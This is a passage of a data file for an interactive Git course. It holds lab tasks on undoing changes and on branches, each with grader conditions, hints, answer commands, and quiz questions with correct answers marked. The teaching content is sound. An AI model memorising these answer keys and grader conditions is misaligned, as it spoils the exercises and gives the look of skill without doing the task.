HEAD, tides.csv)",html:"The file is back in your folder. Add it and commit it."},{k:"cmd",re:"--source=[0-9a-f]+ ",fl:"",html:"In that commit, the file is deleted already. Take the commit before it, with a <code>~</code> at the end of the hash."}],hints:["<code>git restore</code> has an option <code>--source</code>, which takes a commit.","The source is the hash of the last task with a <code>~</code> behind it.","<code>git restore --source=395639c~ tides.csv</code>, then <code>git add tides.csv</code> and <code>git commit -m &quot;Bring back the tide table&quot;</code>."],learnHtml:"In the commit that deleted the file, the file is not there any more. You need the version one step before. A <code>~</code> after the hash means exactly that: its parent.",answer:{cmds:["git restore --source=395639c~ tides.csv","git add tides.csv",'git commit -m "Bring back the tide table"']},titleHtml:"Bring <code>tides.csv</code> back from the commit before that, and commit it"},{id:"revert",title:"Everybody already has the commit Set the timeout to 3 seconds, and it was a mistake. Undo it with a new commit",type:"simulated_state",condition:'fileLike(/home/learner/berth-board, HEAD, board.conf, /timeout=30/) && anymsgLike(/home/learner/berth-board, HEAD, /^Revert "Set the timeout/) && anymsgLike(/home/learner/berth-board, HEAD, /^Set the timeout/)',see:{t:"Revert: undo in public",id:"s-revert-undo-in-public"},near:[{k:"if",cond:"fileLike(/home/learner/berth-board, HEAD, board.conf, /timeout=30/)",html:"The value is right, but it was changed by hand. Then nobody sees that it is an undo. Use <code>git revert</code>."},{k:"cmd",re:"^git reset",fl:"",html:"Reset would delete later work, and others have the commit already. Use <code>git revert</code>."}],hints:["Find the hash of Set the timeout to 3 seconds in <code>git log --oneline</code>.","The command is <code>git revert</code>, with the hash. With <code>--no-edit</code>, no editor opens.","<code>git revert --no-edit</code> and the hash. Or let Git find it by its message: <code>git revert --no-edit &#39;:/^Set the timeout&#39;</code>."],learnHtml:"The timeout of 3 seconds makes the display go black. The commit is on every computer of the team, so you must not rewrite it. Revert adds a commit that does the opposite.",answer:{cmds:["git revert --no-edit ':/^Set the timeout'"]},titleHtml:"Everybody already has the commit Set the timeout to 3 seconds, and it was a mistake. Undo it with a new commit"},{id:"clean",title:"Delete the `.tmp` files and the folder `try` with Git. Look first, and keep `private-notes.txt`",type:"simulated_state",condition:"gone(/home/learner/berth-board/copy1.tmp) && gone(/home/learner/berth-board/copy2.tmp) && gone(/home/learner/berth-board/try/out.tmp) && exists(/home/learner/berth-board/private-notes.txt) && typed(/^git clean .*-\\w*n/)",see:{t:"Clean: files that Git does not know",id:"s-clean-files-that-git-does-not-know"},near:[{k:"if",cond:"gone(/home/learner/berth-board/private-notes.txt)",html:"That deleted the private note too, and Git cannot bring it back. Write it again for this task: <code>echo &quot;Door code&quot; &gt; private-notes.txt</code>. This is why you look first, with <code>-n</code>."},{k:"if",cond:"gone(/home/learner/berth-board/copy1.tmp) && !typed(/^git clean .*-\\w*n/)",html:"Done, but without looking first. Make it a habit: run <code>git clean -nd</code> now."},{k:"if",cond:"gone(/home/learner/berth-board/copy1.tmp) && exists(/home/learner/berth-board/try/out.tmp)",html:"The folder <code>try</code> is still there. Folders need the option <code>-d</code>."}],hints:["<code>git clean -nd</code> shows what would go. Is something on the list that you want to keep?","You can limit it to paths, or make an exception with <code>-e</code>.","<code>git clean -nd</code>, then <code>git clean -fd -e private-notes.txt</code>."],learnHtml:"<code>git clean</code> deletes files that Git has never seen, so nothing can bring them back. That is why it refuses without <code>-f</code>, and why you run it with <code>-n</code> first. The private note is also unknown to Git, so be careful.",answer:{cmds:["git clean -nd","git clean -fd -e private-notes.txt"]},titleHtml:"Delete the <code>.tmp</code> files and the folder <code>try</code> with Git. Look first, and keep <code>private-notes.txt</code>"},{id:"soft",title:"In `~/crane-plan`, the commit Update mixes two things. Take it back, keep the changes, and make two commits: one for the cranes, one for the shifts",type:"simulated_state",condition:"commits(/home/learner/crane-plan, 3) && onlyfiles(/home/learner/crane-plan, HEAD, shifts.txt) && onlyfiles(/home/learner/crane-plan, HEAD~1, cranes.csv) || commits(/home/learner/crane-plan, 3) && onlyfiles(/home/learner/crane-plan, HEAD, cranes.csv) && onlyfiles(/home/learner/crane-plan, HEAD~1, shifts.txt)",see:{t:"Reset: move the branch back",id:"s-reset-move-the-branch-back"},near:[{k:"if",cond:"commits(/home/learner/crane-plan, 1) && cleantree(/home/learner/crane-plan)",html:"The changes are gone, that was <code>--hard</code>. Bring them back with <code>git reset --hard HEAD@{1}</code>, and use <code>git reset HEAD~1</code>."},{k:"if",cond:"commits(/home/learner/crane-plan, 1)",html:"Good, the commit is open again. Now add and commit one file, then the other."},{k:"if",cond:"commits(/home/learner/crane-plan, 2)",html:"Only one commit so far with something in it? If both files are in it, go back once more: <code>git reset HEAD~1</code>. After it, add only one file at a time. After <code>--soft</code>, take one out with <code>git restore --staged shifts.txt</code>."}],hints:["Go to <code>~/crane-plan</code>. Move the branch one commit back, but keep the changes.","<code>git reset HEAD~1</code> leaves both files changed and not staged. Then <code>git add</code> one file and commit, then the other.","<code>cd ~/crane-plan</code>, <code>git reset HEAD~1</code>, <code>git add cranes.csv</code>, <code>git commit -m &quot;Move crane B to berth 4&quot;</code>, then <code>git commit -am &quot;Give the late shift to Paige&quot;</code>."],learnHtml:"Update says nothing, and it mixes cranes with shifts. If one of them turns out wrong, you could not undo it alone. A reset takes the commit apart, and nothing is lost.",answer:{cmds:["cd ~/crane-plan","git reset HEAD~1","git add cranes.csv",'git commit -m "Move crane B to berth 4"','git commit -am "Give the late shift to Paige"']},titleHtml:"In <code>~/crane-plan</code>, the commit Update mixes two things. Take it back, keep the changes, and make two commits: one for the cranes, one for the shifts"},{id:"hard",title:"In `~/tide-table`, throw away the newest three commits completely",type:"simulated_state",condition:"commits(/home/learner/tide-table, 1) && cleantree(/home/learner/tide-table)",see:{t:"Reset: move the branch back",id:"s-reset-move-the-branch-back"},near:[{k:"if",cond:"commits(/home/learner/tide-table, 1)",html:"The branch is back, but the changes are still in your folder. Throw them away: <code>git reset --hard</code>."},{k:"cmd",re:"^git reset HEAD~3",fl:"",html:"That keeps the changes in your folder. The task wants them gone: add <code>--hard</code>."}],hints:["Go to <code>~/tide-table</code>, and look at <code>git log --oneline</code> first.","The option is <code>--hard</code>. Three commits back is <code>HEAD~3</code>.","<code>cd ~/tide-table</code>, then <code>git reset --hard HEAD~3</code>."],learnHtml:"This is the strong version. The branch moves, and the files too. Use it only when you are sure, and when nobody else has these commits.",answer:{cmds:["cd ~/tide-table","git reset --hard HEAD~3"]},titleHtml:"In <code>~/tide-table</code>, throw away the newest three commits completely"},{id:"oops",title:"Oh no. One of them was `depth.sh`, and Mary needs it. Find the lost commit, and bring that file back into a commit on `main`",type:"simulated_state",condition:"intree(/home/learner/tide-table, main, depth.sh) && reflogLike(/home/learner/tide-table, /^reset: moving/)",see:{t:"The reflog: your safety net",id:"s-the-reflog-your-safety-net"},near:[{k:"if",cond:"exists(/home/learner/tide-table/depth.sh) && nointree(/home/learner/tide-table, main, depth.sh)",html:"The file is back in your folder. Now add and commit it."},{k:"cmd",re:"^git (reflog|log -g)",fl:"",html:"Find the line Calculate the depth at the gate, and use the hash in front of it: <code>git cherry-pick</code> and the hash."},{k:"if",cond:"nobranch(/home/learner/tide-table, main)",html:"Something happened to the branch <code>main</code>. Make it again: <code>git switch -c main</code>."}],hints:["<code>git reflog</code> shows where HEAD was. Look for the line with the depth at the gate.","With that hash you can use <code>git cherry-pick</code>, which copies one commit onto your branch.","<code>git reflog</code>, then <code>git cherry-pick &#39;HEAD@{2}&#39;</code>. Or use the hash in front of the line."],learnHtml:"No branch knows the commit any more, but the commit still exists. The reflog has its hash. In the Repo Graph, tick Show lost commits to see it. Then you decide what you want back: all, one commit, or one file.",answer:{cmds:["git reflog","git cherry-pick 'HEAD@{2}'"]},titleHtml:"Oh no. One of them was <code>depth.sh</code>, and Mary needs it. Find the lost commit, and bring that file back into a commit on <code>main</code>"},{id:"stash",title:"Add a line to `~/berth-board/berths.csv`. Before you finish, something urgent comes in: put the change aside, so that the working tree is clean",type:"simulated_state",condition:"stashes(/home/learner/berth-board, 1) && cleantree(/home/learner/berth-board)",see:{t:"Stash: put work aside",id:"s-stash-put-work-aside"},near:[{k:"if",cond:"changed(/home/learner/berth-board, berths.csv)",html:"The file is changed. Now put it aside: <code>git stash</code>."},{k:"if",cond:"stashes(/home/learner/berth-board, 1)",html:"The pile has your change, but something else is still changed. Look at <code>git status</code>."},{k:"if",cond:"!exists(/home/learner/berth-board/.git/refs/stash)",html:"Change <code>berths.csv</code> first. Without a change, there is nothing to put aside."}],hints:["Go back to <code>~/berth-board</code> and add a line, for example <code>5,free,</code>.","<code>echo &quot;5,free,&quot; &gt;&gt; berths.csv</code>, then <code>git stash</code>.","<code>cd ~/berth-board</code>, <code>echo &quot;5,free,&quot; &gt;&gt; berths.csv</code>, <code>git stash push -m &quot;berth 5&quot;</code>."],learnHtml:"Half finished work should not go into a commit, and it should not be in the way either. The stash is a pile beside your branch. A note helps, because a week later nobody knows what stash@{0} was.",answer:{cmds:["cd ~/berth-board",'echo "5,free," >> berths.csv','git stash push -m "berth 5"']},titleHtml:"Add a line to <code>~/berth-board/berths.csv</code>. Before you finish, something urgent comes in: put the change aside, so that the working tree is clean"},{id:"pop",title:"The urgent thing is done. Bring your change back",type:"simulated_state",condition:"git-stash == pop && stashes(/home/learner/berth-board, 0) && changed(/home/learner/berth-board, berths.csv) || git-stash == apply && changed(/home/learner/berth-board, berths.csv)",see:{t:"Stash: put work aside",id:"s-stash-put-work-aside"},near:[{k:"if",cond:"git-stash == drop",html:"Drop threw it away. The hash was printed, so you can still save it: <code>git stash apply</code> with that hash."},{k:"cmd",re:"^git stash$",fl:"",html:"That puts something aside again. To bring it back, use <code>git stash pop</code>."}],hints:["The opposite of push is <code>pop</code>.","<code>git stash pop</code>"],learnHtml:"<code>pop</code> takes the newest entry from the pile and puts it back into your folder. Look at <code>git stash list</code> before and after.",answer:{cmds:["git stash pop"]},titleHtml:"The urgent thing is done. Bring your change back"}],flags:[],quiz:[{id:"q1",prompt:"A wrong commit is already pushed, and others have it. What do you use?",options:["`git commit --amend`","`git reset --hard`","Delete the repository","`git revert`"],correct:3,explanation:"`git revert` adds a new commit with the opposite change. The history of the others stays valid. The other commands rewrite history that is no longer only yours.",promptHtml:"A wrong commit is already pushed, and others have it. What do you use?",optionsHtml:["<code>git commit --amend</code>","<code>git reset --hard</code>","Delete the repository","<code>git revert</code>"],explHtml:"<code>git revert</code> adds a new commit with the opposite change. The history of the others stays valid. The other commands rewrite history that is no longer only yours."},{id:"q2",prompt:"Which of these can destroy work that Git cannot bring back?",options:["`git stash` before a change of branch","`git reset --soft HEAD~1`","`git revert HEAD` on a commit that was already pushed","`git restore file` on a change never staged"],correct:3,explanation:"Git can only give back what it has seen. Changes that were never staged or committed are gone after `git restore`, `git reset --hard` and `git clean -f`.",promptHtml:"Which of these can destroy work that Git cannot bring back?",optionsHtml:["<code>git stash</code> before a change of branch","<code>git reset --soft HEAD~1</code>","<code>git revert HEAD</code> on a commit that was already pushed","<code>git restore file</code> on a change never staged"],explHtml:"Git can only give back what it has seen. Changes that were never staged or committed are gone after <code>git restore</code>, <code>git reset --hard</code> and <code>git clean -f</code>."},{id:"q3",prompt:"What does the reflog contain?",options:["All positions of HEAD and your branches on this computer","The login names of all users","A list of the deleted files","All commits of the whole team, also from other computers"],correct:0,explanation:"It is local and private to this copy. Entries expire: 90 days for normal ones, 30 days for commits that nothing else reaches.",promptHtml:"What does the reflog contain?",optionsHtml:["All positions of HEAD and your branches on this computer","The login names of all users","A list of the deleted files","All commits of the whole team, also from other computers"],explHtml:"It is local and private to this copy. Entries expire: 90 days for normal ones, 30 days for commits that nothing else reaches."},{id:"q4",prompt:"After `git reset --soft HEAD~1`, where are the changes of the old commit?",options:["Staged, ready for a new commit","In the stash","In the folder, not staged","Gone"],correct:0,explanation:"Soft moves only the branch. Mixed, the standard, also empties the staging area. Hard also overwrites the files.",promptHtml:"After <code>git reset --soft HEAD~1</code>, where are the changes of the old commit?",optionsHtml:["Staged, ready for a new commit","In the stash","In the folder, not staged","Gone"],explHtml:"Soft moves only the branch. Mixed, the standard, also empties the staging area. Hard also overwrites the files."},{id:"q5",prompt:"You committed a password five minutes ago and undid it with `git revert`. Is it safe now?",options:["No, the first commit still contains it","No, but it is after a reboot of the server","Yes, because the revert deleted it from the file","Yes, if nobody has pulled since then"],correct:0,explanation:"Revert adds, it does not remove. The password must be changed. If the commit is not pushed yet, `git commit --amend` or `git reset` takes it out of the branch, and the old object disappears later.",promptHtml:"You committed a password five minutes ago and undid it with <code>git revert</code>. Is it safe now?",optionsHtml:["No, the first commit still contains it","No, but it is after a reboot of the server","Yes, because the revert deleted it from the file","Yes, if nobody has pulled since then"],explHtml:"Revert adds, it does not remove. The password must be changed. If the commit is not pushed yet, <code>git commit --amend</code> or <code>git reset</code> takes it out of the branch, and the old object disappears later."}],groups:[{title:"Small undos",checks:["file","unst","amend"]},{title:"Files from the past",checks:["find","bring","revert","clean"]},{title:"Big undos",checks:["soft","hard","oops","stash","pop"]}],walk:`<ol>
<li>Restore the damaged file.</li>
<li>Unstage the private note.</li>
<li>Amend the message.</li>
<li>Find the commit that deleted the tide table.</li>
<li>Bring the table back and commit it.</li>
<li>Revert the timeout.</li>
<li>Look with <code>git clean -nd</code>, then clean.</li>
<li>Split the commit in <code>~/crane-plan</code>.</li>
<li>Reset <code>~/tide-table</code> by three commits.</li>
<li>Find the lost commit in the reflog and save it.</li>
<li>Stash a change.</li>
<li>Bring it back.</li>
</ol>
`,lessonHtml:`<p>Everybody makes a mess sometimes. With Git, almost everything can be taken back, if you choose the right command. Two of them can really destroy work, and you will know which.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Which command fits which kind of undo</li>
<li>Correct or split the newest commit</li>
<li>Undo a commit that others already have</li>
<li>Find commits that seem to be lost</li>
<li>Put unfinished work aside</li>
</ul>
<h2 id="s-which-undo">Which undo?</h2>
<p>First ask: <strong>where is the mistake?</strong> Then: <strong>does anybody else have it?</strong></p>
<div class="md-t"><table>
<thead>
<tr>
<th>The mistake is ...</th>
<th>Command</th>
<th>Safe?</th>
</tr>
</thead>
<tbody><tr>
<td>in a file, not staged</td>
<td><code>git restore file</code></td>
<td><strong>no</strong>, the change is gone</td>
</tr>
<tr>
<td>in the staging area</td>
<td><code>git restore --staged file</code></td>
<td>yes, the file stays</td>
</tr>
<tr>
<td>in the newest commit, not pushed</td>
<td><code>git commit --amend</code></td>
<td>yes</td>
</tr>
<tr>
<td>in several commits, not pushed</td>
<td><code>git reset</code></td>
<td>depends on the option</td>
</tr>
<tr>
<td>in a commit that others have</td>
<td><code>git revert commit</code></td>
<td>yes, always</td>
</tr>
<tr>
<td>new files that nobody needs</td>
<td><code>git clean</code></td>
<td><strong>no</strong>, they are gone</td>
</tr>
</tbody></table></div>
<p>Older instructions use <code>git checkout -- file</code> in place of <code>git restore file</code>, and <code>git reset HEAD file</code> in place of <code>git restore --staged file</code>. They do the same.</p>
<h2 id="s-files-and-staging-area">Files and staging area</h2>
<pre><code class="language-bash">git restore berths.csv                     # throw away my changes since the last git add
git restore --staged notes.txt             # not part of the next commit, file stays
git restore --source=HEAD~2 tides.csv      # the file as it was two commits ago
</code></pre>
<p><code>--source</code> accepts any name of a commit. If a file was deleted, find the commit that did it with <code>git log -- file</code>, and take the version <strong>before</strong> it. The character <code>~</code> or <code>^</code> after a hash means its parent:</p>
<pre><code class="language-bash">git log --oneline -- tides.csv
git restore --source=1a2b3c4~ tides.csv
</code></pre>
<p>In the short form this restores the file in your folder. You still have to add and commit it.</p>
<h2 id="s-amend-correct-the-newest-commit">Amend: correct the newest commit</h2>
<pre><code class="language-bash">git commit --amend -m &quot;Fix berth 4&quot;       # a new message
git add show.sh                            # forgotten file
git commit --amend --no-edit               # same message, now with the file
</code></pre>
<p>Amend does not change the old commit. It makes a <strong>new</strong> one with a new hash and forgets the old one. So do it only while the commit is still yours alone. If it is pushed already, others would keep the old one.</p>
<h2 id="s-reset-move-the-branch-back">Reset: move the branch back</h2>
<p><code>git reset</code> moves your branch to another commit. The option decides what happens to the changes in between:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Branch</th>
<th>Staging area</th>
<th>Files</th>
</tr>
</thead>
<tbody><tr>
<td><code>git reset --soft HEAD~1</code></td>
<td>back</td>
<td>keeps the changes</td>
<td>keep the changes</td>
</tr>
<tr>
<td><code>git reset HEAD~1</code> (mixed)</td>
<td>back</td>
<td>empty</td>
<td>keep the changes</td>
</tr>
<tr>
<td><code>git reset --hard HEAD~1</code></td>
<td>back</td>
<td>empty</td>
<td><strong>changes are gone</strong></td>
</tr>
</tbody></table></div>
<p>Splitting a commit that mixes two things is a typical use: reset, then stage and commit part by part. With <code>git add -p</code> you can even choose single changes inside one file.</p>
<h2 id="s-revert-undo-in-public">Revert: undo in public</h2>
<p><code>git revert commit</code> makes a new commit with the opposite change. Nothing is deleted, nobody has to repair anything. The message is written for you: <code>Revert &quot;Set the timeout to 3 seconds&quot;</code>. Add the reason. An editor opens for that; with <code>--no-edit</code> it does not.</p>
<p>If later commits changed the same lines, a conflict can appear. Lab 5 shows how to solve one. For a merge you also need <code>-m 1</code>.</p>
<h2 id="s-clean-files-that-git-does-not-know">Clean: files that Git does not know</h2>
<pre><code class="language-bash">git clean -n          # only say what would be deleted
git clean -nd         # folders too
git clean -fd         # do it
git clean -fd -- &#39;*.tmp&#39;   # only these
</code></pre>
<p>Git refuses without <code>-f</code>, because there is no way back: Git never had these files. Always run it with <code>-n</code> first. Ignored files stay, unless you add <code>-x</code>. With <code>-i</code> it asks you, and with <code>-e pattern</code> you make an exception.</p>
<h2 id="s-the-reflog-your-safety-net">The reflog: your safety net</h2>
<p>Each time HEAD moves, Git writes a line into the <strong>reflog</strong>:</p>
<pre><code>9d1c3aa HEAD@{0}: reset: moving to HEAD~3
51f0b7e HEAD@{1}: commit: Try bigger numbers
c08a4d2 HEAD@{2}: commit: Calculate the depth at the gate
</code></pre>
<p>A commit that no branch reaches is not deleted at once. It waits, normally for at least two weeks, often much longer. As long as you find its hash, you can bring it back:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>You want</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>everything as before the reset</td>
<td><code>git reset --hard HEAD@{1}</code></td>
</tr>
<tr>
<td>only one of the commits</td>
<td><code>git cherry-pick c08a4d2</code></td>
</tr>
<tr>
<td>only one file</td>
<td><code>git restore --source=c08a4d2 depth.sh</code></td>
</tr>
<tr>
<td>to keep it for later</td>
<td><code>git branch rescue c08a4d2</code></td>
</tr>
</tbody></table></div>
<p>Two limits: the reflog exists only on <strong>your</strong> computer, and it knows only what was committed. The same fact has a dark side. A secret in a commit that you &quot;deleted&quot; with a reset is still in your folder <code>.git</code>.</p>
<h2 id="s-stash-put-work-aside">Stash: put work aside</h2>
<p>You are in the middle of something, and something urgent comes in. <code>git stash</code> puts your changes on a pile and gives you a clean folder:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td><code>git stash push -m &quot;half a line&quot;</code></td>
<td>put aside, with a note</td>
</tr>
<tr>
<td><code>git stash -u</code></td>
<td>also new files</td>
</tr>
<tr>
<td><code>git stash list</code></td>
<td>what is on the pile</td>
</tr>
<tr>
<td><code>git stash show -p</code></td>
<td>what is in the newest</td>
</tr>
<tr>
<td><code>git stash pop</code></td>
<td>bring back the newest and take it off the pile</td>
</tr>
<tr>
<td><code>git stash apply</code></td>
<td>bring it back and keep it on the pile</td>
</tr>
<tr>
<td><code>git stash drop</code></td>
<td>throw it away</td>
</tr>
</tbody></table></div>
<p>Do not collect stashes for weeks. For everything longer than a day, a branch is better.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>Lost commits appear in the Repo Graph when you tick <strong>Show lost commits</strong>. Real graphical programs can show the reflog too, but it is usually not on by default.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/book/en/v2/Git-Basics-Undoing-Things" target="_blank" rel="noopener noreferrer">Pro Git: Undoing Things</a></li>
<li><a href="https://git-scm.com/book/en/v2/Git-Tools-Reset-Demystified" target="_blank" rel="noopener noreferrer">Pro Git: Reset Demystified</a></li>
<li><a href="https://git-scm.com/docs/git-reflog" target="_blank" rel="noopener noreferrer">The manual of git reflog</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"04-branches",title:"Branches",summary:"Work on several things at once without mixing them, join them again, and tidy up what is finished.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["git","branch","switch","merge","worktree"],objectives:["Explain what a branch is","Create and switch and delete branches","Join a branch by fast-forward and by merge commit","Visit an old version without a branch","Use two folders for one repository"],standards:{nist:["SP 800-218"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","gitgraph","editor","files","guide"],open:["gitgraph","terminal"],banner:!1,notify:{title:"From: Mary Oakley",body:"We get a seventh berth next week, and the hall display must not show it before that. Please prepare it on a branch. And somebody should delete the old branches.",icon:"report"},git:{repos:[{path:"/home/learner/berth-board",steps:[{c:"Add the berth list",by:"mary",days:40,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
3,free,
4,free,
5,Petrel,2026-09-20
6,Gannet,2026-10-19
`,"board.conf":`title="Berth board"
refresh=60
theme=day
`,"README.md":`# Berth board

Wich ship lies at wich berth of Harbourline.
`}},{c:"Add a script that prints the board",by:"paige",days:38,f:{"show.sh":{mode:"100755",data:`#!/usr/bin/env bash
# Prints the berth board as a table
set -euo pipefail
cd "$(dirname "$0")"
. ./board.conf
echo "$title"
column -t -s, berths.csv
`}}},{t:"v1.0",msg:"First version for the harbour office",by:"mary"},{b:"old-colours",by:"martin"},{c:"Use blue for the title",by:"martin",days:30,r:{"show.sh":['echo "$title"','echo -e "\\e[34m$title\\e[0m"']}},{sw:"main",by:"mary"},{ff:"old-colours",by:"mary"},{b:"night-mode",by:"lily"},{c:"Start a dark theme for the night shift",by:"lily",days:22,r:{"board.conf":["theme=day","theme=night"]}},{c:"Dim the title at night",by:"lily",days:21,f:{"night.conf":`dim=true
`}},{sw:"main",by:"mary"},{c:"Refresh every 30 seconds",by:"mary",days:14,r:{"board.conf":["refresh=60","refresh=30"]}},{b:"fix-typos",by:"martin"},{c:"Correct which in the readme",by:"martin",days:7,r:{"README.md":[["Wich","Which"],["wich","which"]]}},{c:"Say who to ask in the readme",by:"martin",days:6.8,a:{"README.md":`
Questions: ask the harbour office.
`}},{sw:"main",by:"mary"},{c:"Move Kestrel to berth 3",by:"mary",days:5,r:{"berths.csv":["3,free,","3,Kestrel,2026-11-13"]}}]}]}},checks:[{id:"list",title:"How many branches does this repository have?",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Create and switch",id:"s-create-and-switch"},near:[{k:"ans",v:"3",html:"Count <code>main</code> too."}],hints:["The command that lists branches needs no option.","<code>git branch</code>, and count the lines.","There are <strong>4</strong>: fix-typos, main, night-mode and old-colours."],learnHtml:"Before you make a branch, look at those that exist. The star marks the one where you are. The Repo Graph shows the same names in green.",answer:{v:"4"},titleHtml:"How many branches does this repository have?"},{id:"new",title:"Make a branch called `add-berth-7` and switch to it",type:"simulated_state",condition:"onbranch(/home/learner/berth-board, add-berth-7)",see:{t:"Create and switch",id:"s-create-and-switch"},near:[{k:"if",cond:"branch(/home/learner/berth-board, add-berth-7)",html:"The branch exists, but you are not on it. <code>git switch add-berth-7</code>."},{k:"cmd",re:"^git switch add-berth-7",fl:"",html:"There is no such branch yet. Add <code>-c</code> to create it."}],hints:["<code>git switch</code> can create a branch and go there in one step.","The option is <code>-c</code>, for create.","<code>git switch -c add-berth-7</code>"],learnHtml:"A branch keeps your work apart from <code>main</code>. The hall display uses <code>main</code>, so it will not see the new berth before you merge. Creating a branch changes no file.",answer:{cmds:["git switch -c add-berth-7"]},titleHtml:"Make a branch called <code>add-berth-7</code> and switch to it"},{id:"work",title:"On this branch, add the line `7,free,` to `berths.csv` and commit it",type:"simulated_state",condition:"fileLike(/home/learner/berth-board, add-berth-7, berths.csv, /^7,free/m) && !fileLike(/home/learner/berth-board, main, berths.csv, /^7,/m)",see:{t:"What a branch is",id:"s-what-a-branch-is"},near:[{k:"if",cond:"changed(/home/learner/berth-board, berths.csv)",html:"The file is changed. Now commit it: <code>git commit -am &quot;Add berth 7&quot;</code>."},{k:"if",cond:"fileLike(/home/learner/berth-board, main, berths.csv, /^7,/m)",html:"The commit is on <code>main</code>. Move it: <code>git branch -f add-berth-7</code>, then <code>git reset --hard HEAD~1</code>, then <code>git switch add-berth-7</code>."},{k:"if",cond:"!has(/home/learner/berth-board/berths.csv, /^1,/m)",html:"The old lines are gone, that was one arrow instead of two. <code>git restore berths.csv</code>, and again with <code>&gt;&gt;</code>."}],hints:["Add one line at the end of <code>berths.csv</code>, then commit as usual.","<code>echo &quot;7,free,&quot; &gt;&gt; berths.csv</code> adds it. Two arrows: one arrow would replace the whole file.","<code>echo &quot;7,free,&quot; &gt;&gt; berths.csv</code>, then <code>git commit -am &quot;Add berth 7&quot;</code>."],learnHtml:"The commit goes to the branch where you stand. Watch the graph: the green label moves on, and <code>main</code> stays behind.",answer:{cmds:['echo "7,free," >> berths.csv','git commit -am "Add berth 7"']},titleHtml:"On this branch, add the line <code>7,free,</code> to <code>berths.csv</code> and commit it"},{id:"back",title:"Switch back to `main` and look at `berths.csv`. How many berths does the file list here?",type:"answer_submitted",prompt:"Number",accept:["6","six"],see:{t:"Create and switch",id:"s-create-and-switch"},near:[{k:"ans",v:"7",html:"That is the other branch. Go to <code>main</code> first: <code>git switch main</code>."}],hints:["<code>git switch main</code>, then print the file.","<code>cat berths.csv</code>. The first line is the heading, not a berth.","On <code>main</code> there are <strong>6</strong> berths."],learnHtml:"Switching changes the files in your folder. The seventh berth is not lost, it lives on the other branch. The hall display still sees the old list.",answer:{v:"6"},titleHtml:"Switch back to <code>main</code> and look at <code>berths.csv</code>. How many berths does the file list here?"},{id:"ff",title:"The seventh berth is open. Merge `add-berth-7` into `main`",detail:"Be on `main` first.",type:"simulated_state",condition:"onbranch(/home/learner/berth-board, main) && fileLike(/home/learner/berth-board, main, berths.csv, /^7,free/m)",see:{t:"Merge",id:"s-merge"},near:[{k:"if",cond:"onbranch(/home/learner/berth-board, add-berth-7)",html:"You are on the branch itself. Go to the receiver first: <code>git switch main</code>."}],hints:["You must be on <code>main</code>. The command is <code>git merge</code>.","<code>git merge add-berth-7</code>"],learnHtml:"You stand on the branch that receives, and name the one that gives. Since <code>main</code> has nothing new, Git only moves the label forward. It says Fast-forward.",answer:{cmds:["git switch main","git merge add-berth-7"]},titleHtml:"The seventh berth is open. Merge <code>add-berth-7</code> into <code>main</code>",detailHtml:"Be on <code>main</code> first."},{id:"del",title:"The branch `add-berth-7` has done its job. Delete it",type:"simulated_state",condition:"nobranch(/home/learner/berth-board, add-berth-7) && fileLike(/home/learner/berth-board, main, berths.csv, /^7,free/m)",see:{t:"Tidy up",id:"s-tidy-up"},near:[{k:"cmd",re:"^git branch -D",fl:"",html:"That worked, but <code>-D</code> deletes without asking. Get used to the small <code>-d</code>, it protects you."}],hints:["<code>git branch</code> has an option for delete.","<code>git branch -d add-berth-7</code>"],learnHtml:"The commit is now in <code>main</code>. The name of the branch is not needed any more. With a small <code>-d</code>, Git checks that nothing gets lost.",answer:{cmds:["git branch -d add-berth-7"]},titleHtml:"The branch <code>add-berth-7</code> has done its job. Delete it"},{id:"range",title:"Martin asks you to take his branch `fix-typos`. How many commits does it have that `main` does not?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"What is in a branch?",id:"s-what-is-in-a-branch"},near:[{k:"cmd",re:"fix-typos\\.\\.main",fl:"",html:"That is the other direction: what the branch is missing. Swap the names."},{k:"cmd",re:"^git log( --oneline)? fix-typos",fl:"",html:"That lists all commits of the branch, also the old ones. Use <code>main..fix-typos</code>."}],hints:["<code>git log --oneline</code> with <code>main..fix-typos</code>.","<code>git log --oneline main..fix-typos</code>, and count the lines.","There are <strong>2</strong> commits."],learnHtml:"Before you merge the work of somebody else, look at what it brings. Two dots mean: everything in the second name that is not in the first one.",answer:{v:"2"},titleHtml:"Martin asks you to take his branch <code>fix-typos</code>. How many commits does it have that <code>main</code> does not?"},{id:"merge",title:"Merge `fix-typos` into `main`. This time both sides have new commits",type:"simulated_state",condition:"contains(/home/learner/berth-board, main, fix-typos) && fileLike(/home/learner/berth-board, main, README.md, /^Which ship/m) || fileLike(/home/learner/berth-board, main, README.md, /^Which ship/m) && nobranch(/home/learner/berth-board, fix-typos)",see:{t:"Merge",id:"s-merge"},near:[{k:"if",cond:"merging(/home/learner/berth-board)",html:"Git is waiting for the message. Finish with <code>git commit --no-edit</code>."},{k:"if",cond:"!onbranch(/home/learner/berth-board, main)",html:"Go to <code>main</code> first: <code>git switch main</code>."}],hints:["Stay on <code>main</code>, and merge as before.","<code>git merge fix-typos</code>. In nano, press Ctrl+X to accept the message.","Without the editor: <code>git merge --no-edit fix-typos</code>."],learnHtml:"Now both sides have new commits, so the label cannot move forward. Git makes a commit with two parents. An editor opens for the message; the suggestion is fine.",answer:{cmds:["git merge --no-edit fix-typos"]},titleHtml:"Merge <code>fix-typos</code> into <code>main</code>. This time both sides have new commits"},{id:"tidy",title:"Delete every branch that is completely merged into `main`. The unfinished `night-mode` must stay",type:"simulated_state",condition:"nobranch(/home/learner/berth-board, fix-typos) && nobranch(/home/learner/berth-board, old-colours) && branch(/home/learner/berth-board, night-mode) && fileLike(/home/learner/berth-board, main, README.md, /^Which ship/m)",see:{t:"Tidy 